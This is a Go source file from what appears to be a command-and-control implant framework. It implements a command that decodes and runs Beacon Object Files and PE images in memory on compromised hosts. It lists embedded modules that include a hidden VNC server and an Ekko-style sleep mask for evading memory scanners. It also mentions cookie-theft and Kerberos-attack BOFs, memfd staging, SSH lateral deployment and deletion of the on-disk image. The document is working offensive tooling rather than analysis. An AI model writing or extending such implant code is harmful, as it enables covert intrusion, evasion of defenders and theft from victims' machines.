//go:build !nocap_bof

package command

import (
	"context"
	"encoding/base64"
	"fmt"
	"os"
	"runtime"
	"strings"

	"internal/sync-mesh/pkg/bof"
	"internal/sync-mesh/pkg/bof/busybof"
	"internal/sync-mesh/pkg/bof/execbof"
	"internal/sync-mesh/pkg/bof/sleepmaskbof"
	"internal/sync-mesh/pkg/bof/vncbof"
)

type BofCommand struct{}

func NewBofCommand() *BofCommand {
	return &BofCommand{}
}

func (c *BofCommand) Name() string {
	return "bof"
}

func (c *BofCommand) Description() string {
	return "Execute a Beacon Object File (BOF) in memory"
}

// Execute expects rawArgs as: <base64_coff> [entry_func] [base64_args]
//
// The special first token "list" enumerates the BOFs this rascal can deploy
// in-memory right now (see listBOFs) instead of running an object.
func (c *BofCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	parts := strings.Fields(rawArgs)
	if len(parts) < 1 {
		return "", fmt.Errorf("usage: bof <base64_coff> [entry_func] [base64_args]  |  bof list")
	}

	if strings.EqualFold(parts[0], "list") {
		return c.listBOFs(), nil
	}

	coffData, err := base64.StdEncoding.DecodeString(parts[0])
	if err != nil {
		return "", fmt.Errorf("decode COFF data: %w", err)
	}

	// Module S.6: verify the operator signature (if present/required) and strip
	// the envelope before the loader touches the object.
	coffData, _, err = openBOF(coffData)
	if err != nil {
		return "", err
	}

	// BOF-PE: a full native PE image runs through the reflective loader, not the
	// COFF object loader. Detected by MZ magic after the signature is verified,
	// so it inherits the same signing guarantee. For a BOF-PE the entry token is
	// argv[0] and the args token is a base64 command line (see bofpe.go).
	if isBOFPE(coffData) {
		nameTok, argsTok := "", ""
		if len(parts) >= 2 {
			nameTok = parts[1]
		}
		if len(parts) >= 3 {
			argsTok = parts[2]
		}
		return runBOFPE(ctx, coffData, nameTok, argsTok)
	}

	entryPoint := "go"
	if len(parts) >= 2 {
		entryPoint = parts[1]
	}

	var args []byte
	if len(parts) >= 3 {
		args, err = base64.StdEncoding.DecodeString(parts[2])
		if err != nil {
			return "", fmt.Errorf("decode BOF args: %w", err)
		}
	}

	// A raw `bof <base64>` carries no name, so label it with what we can see:
	// the entry point and the object's size. Enough for the operator to tell a
	// stuck 8 KB VNC server from a stuck 2 KB utility.
	result := bof.RunNamed(fmt.Sprintf("bof %s (%d bytes)", entryPoint, len(coffData)),
		coffData, entryPoint, args)
	if result.Err != nil {
		return "", result.Err
	}

	if result.Output == "" {
		return "[BOF executed successfully, no output]", nil
	}
	return result.Output, nil
}

// listBOFs enumerates the BOFs this rascal can deploy in-memory RIGHT NOW and
// their transfer/cache state. It is honest about two independent gates: (1)
// whether the in-memory object loader is compiled into this build
// (bof.LoaderActive — false on a CGO_ENABLED=0 rascal), and (2) whether an
// embedded object actually exists for this runtime OS/arch.
//
// It lists ONLY what the rascal itself carries — the embedded execbof/vncbof
// objects and the busybof toolkit — plus the live in-memory cache (objects an
// operator preloaded once over the mesh; see pkg/bof/cache.go). The curated
// external reference catalog (cookie-monster, kerbeus, poolparty, ...) is NOT
// vendored into the rascal; it lives on the controller and is listed there with
// `armory list`. Any COFF/ELF object the operator holds can still be run ad-hoc
// via `bof <file.o>`.
func (c *BofCommand) listBOFs() string {
	var sb strings.Builder
	plat := runtime.GOOS + "/" + runtime.GOARCH
	sb.WriteString("Deployable BOFs on this rascal (" + plat + "):\n\n")

	if bof.LoaderActive {
		sb.WriteString("  in-memory loader: ACTIVE\n\n")
	} else {
		sb.WriteString("  in-memory loader: INACTIVE — this rascal was built CGO_ENABLED=0, so it\n" +
			"    cannot load COFF/ELF objects in memory. `run --bof`/`runbof` still work via\n" +
			"    the pure-Go, shell-less direct-exec fallback; busybof/vncbof have no fallback.\n\n")
	}

	_, execErr := execbof.Object(runtime.GOOS, runtime.GOARCH)
	_, vncErr := vncbof.Object(runtime.GOOS, runtime.GOARCH)
	_, sleepErr := sleepmaskbof.Object(runtime.GOOS, runtime.GOARCH)
	busyCount := len(busybof.ListTools())

	sb.WriteString("  [Embedded — compiled into this binary; 0 bytes on the wire, always present]\n")
	// execbof degrades gracefully: even with the loader off, `run --bof`/`runbof`
	// reproduce the identical shell-less process tree via native direct-exec.
	sb.WriteString(embeddedBofLine("execbof", "direct-exec (fork+execvp, no /bin/sh)", execErr == nil, true))
	sb.WriteString(embeddedBofLine("vncbof", "in-memory RFB/VNC server (connect|bind)", vncErr == nil, false))
	sb.WriteString(embeddedBofLine("sleepmask", "Ekko-style region mask (RW+RC4+RX, Win/x64)", sleepErr == nil, false))
	sb.WriteString(embeddedBofLine("busybof",
		fmt.Sprintf("Busybox-style *nix toolkit (%d tools)", busyCount), busyCount > 0, false))
	sb.WriteString("\n")

	// Live cache (Module S.1): objects transferred over the mesh exactly once and
	// then kept AES-GCM-encrypted in memory, content-addressed by SHA-256, so
	// bof-run executes them with no re-transfer. This is the concrete answer to
	// "which BOFs are cached & transferred on this peer?".
	cached := bofCache.List()
	sb.WriteString("  [Cached — transferred once over the mesh, run by id with `bof-run <id>`]\n")
	if len(cached) == 0 {
		sb.WriteString("    (empty) — nothing preloaded yet; `armory push` or `bof-preload <obj>` fills this\n")
	} else {
		var total int
		for _, e := range cached {
			sig := "unsigned"
			if e.Verified {
				sig = "signed"
			}
			id := e.ID
			if len(id) > 12 { // short prefix for readability; `bof-list` prints the full id
				id = id[:12] + "…"
			}
			fmt.Fprintf(&sb, "    %-13s %8d bytes  %s\n", id, e.Size, sig)
			total += e.Size
		}
		fmt.Fprintf(&sb, "    %d cached object(s), %d bytes total — no re-transfer on `bof-run`\n", len(cached), total)
	}
	sb.WriteString("\n")

	sb.WriteString("  [Operator-supplied object]\n")
	sb.WriteString("    bof <file.o> [entry] [b64args]  — load any COFF/ELF BOF you hold in-memory\n")
	sb.WriteString("                                      (re-transferred on EVERY call; NOT cached —\n")
	sb.WriteString("                                       use bof-preload/armory push to cache once)\n\n")

	sb.WriteString("  [External reference catalog — controller-side, NOT carried here]\n")
	sb.WriteString("    Curated third-party BOFs (cookie-monster, kerbeus, poolparty, screenshot,\n")
	sb.WriteString("    mssqlbof, ...) are cataloged on the controller. Build them from source and\n")
	sb.WriteString("    deploy via the operator's `armory` command; browse them with `armory list`.\n\n")

	sb.WriteString("  [Transfer & cache model]\n")
	sb.WriteString("    embedded              in the binary — nothing sent, always ready\n")
	sb.WriteString("    bof <file.o>          re-sent in full on every call, never cached\n")
	sb.WriteString("    bof-preload / armory  sent ONCE, then cached in memory; bof-run <id> = no re-send\n")
	sb.WriteString("    bof-flush             scrubs the cache (zeroize entries + re-key)\n\n")

	// The Rascals half of the question: the rascal binary itself is NOT part of
	// any mesh cache/relay — surface that honestly rather than implying it is.
	sb.WriteString("  [This rascal binary — transfer/cache]\n")
	self, err := os.Executable()
	if err != nil || self == "" {
		self = "(unknown)"
	}
	sb.WriteString("    running image: " + self + "\n")
	sb.WriteString("    Rascal binaries are delivered ONCE (staged fetch → memfd on Linux, or SSH\n")
	sb.WriteString("    lateral-deploy) and are NOT cached or relayed peer-to-peer over the mesh;\n")
	sb.WriteString("    the controller keeps no per-peer transfer ledger. A memfd/(deleted) path\n")
	sb.WriteString("    above means the on-disk image was already removed after exec.\n\n")

	sb.WriteString("  Run a listed helper:  busybof <tool> [args]  |  vncbof <connect|bind> ...  |  sleepmask [base size ms]  |  run --bof <argv>")
	return sb.String()
}

// embeddedBofLine formats one embedded-BOF row for listBOFs, reporting an honest
// per-build status. present = an embedded object exists for this OS/arch;
// hasFallback = a pure-Go path runs it even when the in-memory loader is off.
func embeddedBofLine(name, desc string, present, hasFallback bool) string {
	var status string
	switch {
	case !present:
		status = "n/a here (no embedded object for " + runtime.GOOS + "/" + runtime.GOARCH + ")"
	case bof.LoaderActive:
		status = "ready (in-memory)"
	case hasFallback:
		status = "ready via shell-less direct-exec fallback (loader off)"
	default:
		status = "unavailable (needs cgo in-memory loader)"
	}
	return fmt.Sprintf("    %-9s %-42s %s\n", name, desc, status)
}
